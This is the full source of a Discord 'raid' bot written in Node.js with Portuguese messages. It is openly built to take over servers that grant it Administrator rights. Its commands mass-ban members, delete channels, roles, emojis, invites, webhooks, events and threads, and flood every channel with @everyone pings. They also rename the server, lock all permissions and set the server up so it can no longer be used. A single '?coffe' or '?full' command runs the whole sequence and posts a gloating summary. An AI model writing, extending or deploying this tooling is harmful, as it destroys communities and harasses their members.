const fs = require('fs');
if (fs.existsSync('.env')) {
  for (const line of fs.readFileSync('.env', 'utf8').split('\n')) {
    const m = line.match(/^\s*([\w.-]+)\s*=\s*(.*)\s*$/);
    if (m && !process.env[m[1]]) process.env[m[1]] = m[2].replace(/^["']|["']$/g, '');
  }
}

const express = require('express');
const { Client, GatewayIntentBits, Partials, ChannelType, EmbedBuilder } = require('discord.js');

const PREFIX = '?';
const PING = '@everyone';
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

const RAIDERS = [];

const DEMONS = [
  'Lucifer', 'Belzebuth', 'Asmodeus', 'Leviathan', 'Satanas', 'Baphomet',
  'Abaddon', 'Mammon', 'Astaroth', 'Belial', 'Paimon', 'Moloch', 'Azazel',
  'Lilith', 'Zagan', 'Flauros', 'Andras', 'Baal', 'Dantalion', 'Stolas',
  'Amon', 'Buer', 'Gremory', 'Orobas', 'Sitri', 'Vassago', 'Samigina',
  'Marbas', 'Valefor', 'Aim', 'Naberius', 'Ronove', 'Berith', 'Forneus',
  'Foras', 'Gaap', 'Marchosias', 'Sabnock', 'Shax', 'Vine', 'Bifrons',
  'Vual', 'Halphas', 'Malphas', 'Raum', 'Focalor', 'Vepar',
];

const TEXTOS = [
  'invadido', 'caiu', 'kkkkkk', 'adeus', 'possuido', 'raid', 'perdemos',
  'o servidor morreu', 'volta nunca', 'aceita', 'chora', 'acabou', 'nada aqui',
  'vai com deus', 'obrigado pelos peixes', 'morri', 'abandonado', 'ruina',
  'fim', 'nunca mais', 'boa sorte', 'tchau',
];

const COMANDOS = [
  { cmd: '?d [canais|cargos|emojis|convites|webhooks|eventos|threads]', desc: 'Apaga a estrutura. Sem argumento = tudo.' },
  { cmd: '?b', desc: 'Bane todos os membros baníveis.' },
  { cmd: '?k [nome]', desc: 'Renomeia o servidor e troca ícone/banner. Sem nome = demônio aleatório.' },
  { cmd: '?a', desc: 'Abre tudo: libera view, envio e menção de @everyone em todos os canais.' },
  { cmd: '?f [qtd]', desc: 'Flooda o canal atual com @everyone (padrão 50, máx 200).' },
  { cmd: '?e [qtd]', desc: 'Abre as perms e marca @everyone em TODOS os canais (padrão 20 por canal).' },
  { cmd: '?c [qtd]', desc: 'Cria canais de texto com nomes de demônios (padrão 30, máx 60).' },
  { cmd: '?cv [qtd]', desc: 'Cria canais de voz com nomes de demônios (padrão 15, máx 60).' },
  { cmd: '?r [qtd]', desc: 'Cria cargos demoníacos coloridos (padrão 15, máx 40).' },
  { cmd: '?l', desc: 'Trava todos os canais e zera as permissões de @everyone.' },
  { cmd: '?u', desc: 'Inutiliza as configs: verificação máxima, notificações em tudo, sem afk.' },
  { cmd: '?coffe', desc: 'Raid padrão: ban, nuke, 25 canais, flood pesado, trava e inutiliza.' },
  { cmd: '?full', desc: 'Raid máxima sem argumento: 40 canais, 12 voz, 20 cargos, 40 msgs por canal.' },
  { cmd: '?comandos', desc: 'Mostra esta lista.' },
];

const client = new Client({
  intents: [
    GatewayIntentBits.Guilds,
    GatewayIntentBits.GuildMembers,
    GatewayIntentBits.GuildMessages,
    GatewayIntentBits.MessageContent,
  ],
  partials: [Partials.Channel, Partials.GuildMember],
});

let busy = false;
let falhas = 0;
const stats = { raids: 0, canais: 0, cargos: 0, bans: 0, pings: 0 };

/* ============ HTTP / RENDER ============ */

const app = express();
const PORT = process.env.PORT || 3000;

app.get('/', (req, res) => {
  res.json({
    status: 'online',
    bot: client.user ? client.user.tag : 'conectando',
    guilds: client.guilds.cache.size,
    ping: client.ws.ping,
    uptime: Math.floor(process.uptime()),
    falhas,
    ...stats,
  });
});

app.get('/ping', (req, res) => res.status(200).send('pong'));

app.listen(PORT, () => console.log(`HTTP escutando na porta ${PORT}`));

if (process.env.RENDER_EXTERNAL_URL) {
  setInterval(() => {
    fetch(`${process.env.RENDER_EXTERNAL_URL}/ping`)
      .then((r) => console.log(`[keep-alive] ${r.status}`))
      .catch(() => {});
  }, 4 * 60 * 1000);
}

process.on('unhandledRejection', (e) => console.error('[unhandled]', e));

/* ============ HELPERS ============ */

const pick = (arr, n) => {
  const c = [...arr];
  for (let i = c.length - 1; i > 0; i--) {
    const j = Math.floor(Math.random() * (i + 1));
    [c[i], c[j]] = [c[j], c[i]];
  }
  return c.slice(0, Math.min(n, c.length));
};

const nomeDemonio = () => pick(DEMONS, 1)[0];
const textoRaid = () => `${PING} ${pick(TEXTOS, 1)[0]}`;

function nomesDemonios(qtd) {
  const out = [];
  while (out.length < qtd) out.push(...pick(DEMONS, DEMONS.length));
  return out.slice(0, qtd);
}

const slug = (s) =>
  s.normalize('NFD').replace(/[\u0300-\u036f]/g, '')
    .toLowerCase().replace(/[^a-z0-9]+/g, '-').replace(/^-|-$/g, '');

async function safe(fn, tries = 4) {
  for (let i = 0; i < tries; i++) {
    try {
      return await fn();
    } catch (e) {
      if (e?.retryAfter) await sleep(e.retryAfter * 1000);
      else await sleep(350 * (i + 1));
      if (i === tries - 1) {
        falhas++;
        return null;
      }
    }
  }
  return null;
}

const PODE_FLOOD = new Set([
  ChannelType.GuildText,
  ChannelType.GuildAnnouncement,
  ChannelType.GuildForum,
]);

const envio = (canal, texto) =>
  canal.send({ content: texto, allowedMentions: { parse: ['everyone'] } });

client.once('ready', () => {
  console.log(`Logado como ${client.user.tag} | ${client.guilds.cache.size} servidores`);
});

/* ============ COMANDOS ============ */

client.on('messageCreate', async (msg) => {
  if (!msg.guild || msg.author.bot) return;
  if (!msg.content.startsWith(PREFIX)) return;

  const args = msg.content.slice(PREFIX.length).trim().split(/\s+/);
  const cmd = (args.shift() || '').toLowerCase();

  if (RAIDERS.length && !RAIDERS.includes(msg.author.id)) return;

  if (cmd === 'comandos' || cmd === 'help') {
    const embed = new EmbedBuilder()
      .setTitle('⛧ Comandos')
      .setColor(0x8b0000)
      .setDescription(COMANDOS.map((c) => `**${c.cmd}**\n${c.desc}`).join('\n\n'))
      .setFooter({ text: `prefixo ${PREFIX} • ${client.guilds.cache.size} servidores` });

    return msg.reply({ embeds: [embed] });
  }

  if (cmd === 'ping') return msg.reply(`🏓 ${client.ws.ping}ms`);

  if (busy) return msg.reply('⏳ já tem uma raid rodando, espera acabar.');

  const guild = msg.guild;

  if (!guild.members.me.permissions.has('Administrator')) {
    return msg.reply('me dá **Administrador** primeiro.');
  }

  busy = true;
  falhas = 0;
  try {
    switch (cmd) {
      case 'd': {
        const sub = (args[0] || 'tudo').toLowerCase();
        if (sub === 'canais') await deleteChannels(guild, msg.channel.id);
        else if (sub === 'cargos') await deleteRoles(guild);
        else if (sub === 'emojis') await deleteEmojis(guild);
        else if (sub === 'convites') await deleteInvites(guild);
        else if (sub === 'webhooks') await deleteWebhooks(guild);
        else if (sub === 'eventos') await deleteEventos(guild);
        else if (sub === 'threads') await deleteThreads(guild);
        else {
          await deleteChannels(guild, msg.channel.id);
          await deleteRoles(guild);
          await deleteEmojis(guild);
          await deleteInvites(guild);
          await deleteWebhooks(guild);
          await deleteEventos(guild);
        }
        stats.raids++;
        await envio(msg.channel, `💀 estrutura apagada. falhas: ${falhas}`).catch(() => {});
        break;
      }

      case 'b': {
        const n = await banAll(guild);
        await envio(msg.channel, `🔨 **${n}** banidos. falhas: ${falhas}`).catch(() => {});
        break;
      }

      case 'k': {
        await changeIdentity(guild, msg, args.join(' ') || nomeDemonio());
        await envio(msg.channel, '🖼️ identidade trocada.').catch(() => {});
        break;
      }

      case 'a': {
        const n = await liberarTudo(guild);
        await envio(msg.channel, `🔓 **${n}** canais liberados pra everyone.`).catch(() => {});
        break;
      }

      case 'f': {
        const qtd = Math.min(parseInt(args[0]) || 50, 200);
        await flood(msg.channel, args.slice(1).join(' ') || textoRaid(), qtd);
        break;
      }

      case 'e': {
        const qtd = Math.min(parseInt(args[0]) || 20, 50);
        await liberarTudo(guild);
        const n = await pingarTudo(guild, qtd);
        await envio(msg.channel, `📣 **${n}** pings em **${qtd}** por canal.`).catch(() => {});
        break;
      }

      case 'c': {
        const qtd = Math.min(parseInt(args[0]) || 30, 60);
        const criados = await criarCanais(guild, qtd, ChannelType.GuildText);
        await envio(msg.channel, `😈 **${criados.length}** canais criados.`).catch(() => {});
        break;
      }

      case 'cv': {
        const qtd = Math.min(parseInt(args[0]) || 15, 60);
        const criados = await criarCanais(guild, qtd, ChannelType.GuildVoice);
        await envio(msg.channel, `🔊 **${criados.length}** canais de voz criados.`).catch(() => {});
        break;
      }

      case 'r': {
        const qtd = Math.min(parseInt(args[0]) || 15, 40);
        const criados = await criarCargos(guild, qtd);
        await envio(msg.channel, `⛧ **${criados}** cargos criados.`).catch(() => {});
        break;
      }

      case 'l': {
        const n = await lockAll(guild);
        await envio(msg.channel, `🔒 **${n}** canais travados.`).catch(() => {});
        break;
      }

      case 'u': {
        await inutilizar(guild);
        await envio(msg.channel, `🕳️ configs inutilizadas. falhas: ${falhas}`).catch(() => {});
        break;
      }

      case 'coffe': {
        await runRaid(guild, msg, args, 25, 12, 15, 25);
        break;
      }

      case 'full': {
        await runRaid(guild, msg, [], 40, 12, 20, 40);
        break;
      }
    }
  } catch (err) {
    console.error(err);
    await envio(msg.channel, `❌ erro: \`${err.message}\``).catch(() => {});
  } finally {
    busy = false;
  }
});

/* ============ AÇÕES ============ */

async function criarCanais(guild, qtd = 10, tipo = ChannelType.GuildText) {
  const nomes = nomesDemonios(qtd);

  const categoria = await safe(() =>
    guild.channels.create({
      name: tipo === ChannelType.GuildVoice ? `⛧ voz de ${nomeDemonio()}` : `⛧ ${nomeDemonio()}`,
      type: ChannelType.GuildCategory,
    })
  );

  const criados = [];

  for (const nome of nomes) {
    const ch = await safe(() =>
      guild.channels.create({
        name: slug(nome),
        type: tipo,
        parent: categoria ? categoria.id : null,
      })
    );

    if (!ch) continue;

    criados.push({ canal: ch, nome });
    stats.canais++;

    if (tipo === ChannelType.GuildText) {
      await safe(() => envio(ch, `**${nome}** despertou.`));
    }
    await sleep(260);
  }

  return criados;
}

async function criarCargos(guild, qtd = 10) {
  const nomes = nomesDemonios(qtd);
  let feitos = 0;

  for (const nome of nomes) {
    const ok = await safe(() =>
      guild.roles.create({
        name: `⛧ ${nome}`,
        color: Math.floor(Math.random() * 0xffffff),
        hoist: true,
        mentionable: true,
        reason: 'raid',
      })
    );

    if (ok) {
      feitos++;
      stats.cargos++;
    }
    await sleep(190);
  }

  return feitos;
}

async function liberarTudo(guild) {
  const aberto = {
    ViewChannel: true,
    SendMessages: true,
    SendMessagesInThreads: true,
    ReadMessageHistory: true,
    AddReactions: true,
    MentionEveryone: true,
    EmbedLinks: true,
    AttachFiles: true,
    Connect: true,
    Speak: true,
  };

  await safe(() =>
    guild.roles.everyone.setPermissions([
      'ViewChannel', 'SendMessages', 'SendMessagesInThreads', 'ReadMessageHistory',
      'AddReactions', 'MentionEveryone', 'EmbedLinks', 'AttachFiles', 'Connect', 'Speak',
    ])
  );

  let n = 0;

  for (const [, ch] of guild.channels.cache) {
    const ok = await safe(() => ch.permissionOverwrites.edit(guild.roles.everyone, aberto));
    if (ok) n++;
    await sleep(90);
  }

  return n;
}

async function flood(canal, texto, vezes = 50) {
  for (let i = 0; i < vezes; i++) {
    const ok = await safe(() => envio(canal, texto));
    if (ok) stats.pings++;
  }
}

async function floodDemonios(criados, vezes = 25) {
  for (const { canal, nome } of criados) {
    if (!PODE_FLOOD.has(canal.type)) continue;
    for (let i = 0; i < vezes; i++) {
      const ok = await safe(() => envio(canal, `${PING} **${nome}** ${pick(TEXTOS, 1)[0]}`));
      if (ok) stats.pings++;
    }
    await sleep(150);
  }
}

async function pingarTudo(guild, vezes = 20) {
  const canais = [...guild.channels.cache.values()].filter((c) => PODE_FLOOD.has(c.type));
  let total = 0;

  for (const canal of canais) {
    for (let i = 0; i < vezes; i++) {
      const ok = await safe(() => envio(canal, textoRaid()));
      if (ok) {
        total++;
        stats.pings++;
      }
    }
    await sleep(100);
  }

  return total;
}

async function lockAll(guild) {
  const negado = {
    ViewChannel: false,
    SendMessages: false,
    SendMessagesInThreads: false,
    AddReactions: false,
    CreatePublicThreads: false,
    CreatePrivateThreads: false,
    Connect: false,
    Speak: false,
    MentionEveryone: false,
  };

  let n = 0;

  for (const [, ch] of guild.channels.cache) {
    const ok = await safe(() => ch.permissionOverwrites.edit(guild.roles.everyone, negado));
    if (ok) n++;
    await sleep(100);
  }

  await safe(() => guild.roles.everyone.setPermissions([]));
  await safe(() => guild.roles.everyone.edit({ hoist: true, color: 0x8b0000 }));

  return n;
}

async function inutilizar(guild) {
  await safe(() => guild.setVerificationLevel(4));
  await safe(() => guild.setExplicitContentFilter(2));
  await safe(() => guild.setDefaultMessageNotifications(1));
  await safe(() => guild.setSystemChannelFlags(0b11111));
  await safe(() => guild.setAFKChannel(null));
  await safe(() => guild.setSystemChannel(null));
  await safe(() => guild.edit({ welcomeScreen: { enabled: false } }));
}

async function deleteChannels(guild, keepId) {
  for (const [, ch] of guild.channels.cache) {
    if (ch.id === keepId) continue;
    await safe(() => ch.delete());
    await sleep(100);
  }
}

async function deleteRoles(guild) {
  const me = guild.members.me;
  const roles = [...guild.roles.cache.values()]
    .filter((r) => r.id !== guild.id && !r.managed && r.position < me.roles.highest.position)
    .sort((a, b) => b.position - a.position);

  for (const r of roles) {
    await safe(() => r.delete());
    await sleep(160);
  }
}

async function deleteEmojis(guild) {
  for (const [, e] of guild.emojis.cache) {
    await safe(() => e.delete());
    await sleep(100);
  }
  await safe(() => guild.stickers.fetch());
  for (const [, s] of guild.stickers.cache) {
    await safe(() => s.delete());
    await sleep(100);
  }
}

async function deleteInvites(guild) {
  const invites = await safe(() => guild.invites.fetch());
  if (!invites) return;
  for (const [, inv] of invites) {
    await safe(() => inv.delete());
    await sleep(80);
  }
}

async function deleteWebhooks(guild) {
  const hooks = await safe(() => guild.fetchWebhooks());
  if (!hooks) return;
  for (const [, h] of hooks) {
    await safe(() => h.delete());
    await sleep(80);
  }
}

async function deleteEventos(guild) {
  const ev = await safe(() => guild.scheduledEvents.fetch());
  if (!ev) return;
  for (const [, e] of ev) {
    await safe(() => e.delete());
    await sleep(80);
  }
}

async function deleteThreads(guild) {
  await safe(() => guild.channels.fetchActiveThreads());
  for (const [, t] of guild.channels.cache.filter((c) => c.isThread())) {
    await safe(() => t.delete());
    await sleep(80);
  }
}

async function banAll(guild) {
  const me = guild.members.me;
  const all = await safe(() => guild.members.fetch({ force: true }));
  if (!all) return 0;

  const alvos = all.filter(
    (m) =>
      m.id !== client.user.id &&
      m.bannable &&
      m.roles.highest.position < me.roles.highest.position
  );

  const lista = [...alvos.values()];

  for (let i = 0; i < lista.length; i += 5) {
    await Promise.all(lista.slice(i, i + 5).map((m) => safe(() => m.ban({ reason: 'raid' }))));
    await sleep(820);
  }

  stats.bans += lista.length;
  return lista.length;
}

async function toBuffer(url) {
  const res = await fetch(url);
  return Buffer.from(await res.arrayBuffer());
}

async function changeIdentity(guild, msg, nome) {
  const att = [...msg.attachments.values()];
  const patch = {};

  if (nome) patch.name = nome.slice(0, 100);
  if (att[0]) patch.icon = await safe(() => toBuffer(att[0].url));
  if (att[1]) patch.banner = await safe(() => toBuffer(att[1].url));

  if (!Object.keys(patch).length) throw new Error('manda nome e/ou anexos');
  await safe(() => guild.edit(patch));
}

async function runRaid(guild, msg, args, qtdTexto, qtdVoz, qtdCargos, msgs) {
  const canalOriginal = msg.channel;
  const anexos = [...msg.attachments.values()];
  const passo = async (t) => safe(() => envio(canalOriginal, t));

  await passo('☕ **raid** — 1/11: banindo geral');
  await banAll(guild);

  await passo('☕ 2/11: invocando o nome');
  const patch = { name: (args[0] || nomeDemonio()).slice(0, 100) };
  if (anexos[0]) patch.icon = await safe(() => toBuffer(anexos[0].url));
  if (anexos[1]) patch.banner = await safe(() => toBuffer(anexos[1].url));
  await safe(() => guild.edit(patch));

  await passo('☕ 3/11: apagando canais');
  await deleteChannels(guild, canalOriginal.id);

  await passo('☕ 4/11: apagando cargos, emojis e convites');
  await deleteRoles(guild);
  await deleteEmojis(guild);
  await deleteInvites(guild);

  await passo('☕ 5/11: derrubando webhooks, eventos e threads');
  await deleteWebhooks(guild);
  await deleteEventos(guild);
  await deleteThreads(guild);

  await passo('☕ 6/11: abrindo o portal');
  const textos = await criarCanais(guild, qtdTexto, ChannelType.GuildText);

  await passo('☕ 7/11: câmaras de voz');
  await criarCanais(guild, qtdVoz, ChannelType.GuildVoice);

  await passo('☕ 8/11: selando os cargos');
  await criarCargos(guild, qtdCargos);

  await passo('☕ 9/11: abrindo tudo pra everyone');
  await liberarTudo(guild);

  await passo('☕ 10/11: marcando todo mundo sem parar');
  await floodDemonios(textos, msgs);
  await pingarTudo(guild, Math.max(8, Math.floor(msgs / 3)));

  await passo('☕ 11/11: inutilizando e travando');
  await inutilizar(guild);
  await lockAll(guild);

  const resumo = await safe(() =>
    guild.channels.create({ name: '⛧ fim', type: ChannelType.GuildText })
  );

  if (resumo) {
    await safe(() =>
      envio(
        resumo,
        [
          `${PING} **servidor raidado.**`,
          `canais: ${stats.canais} | cargos: ${stats.cargos} | bans: ${stats.bans} | pings: ${stats.pings}`,
          `falhas: ${falhas}`,
          'esse é o único canal que sobrou aberto.',
        ].join('\n')
      )
    );
  }

  stats.raids++;
  await safe(() => canalOriginal.delete());
}

if (!process.env.TOKEN) {
  console.error('TOKEN ausente nas variáveis de ambiente');
  process.exit(1);
}

client.login(process.env.TOKEN);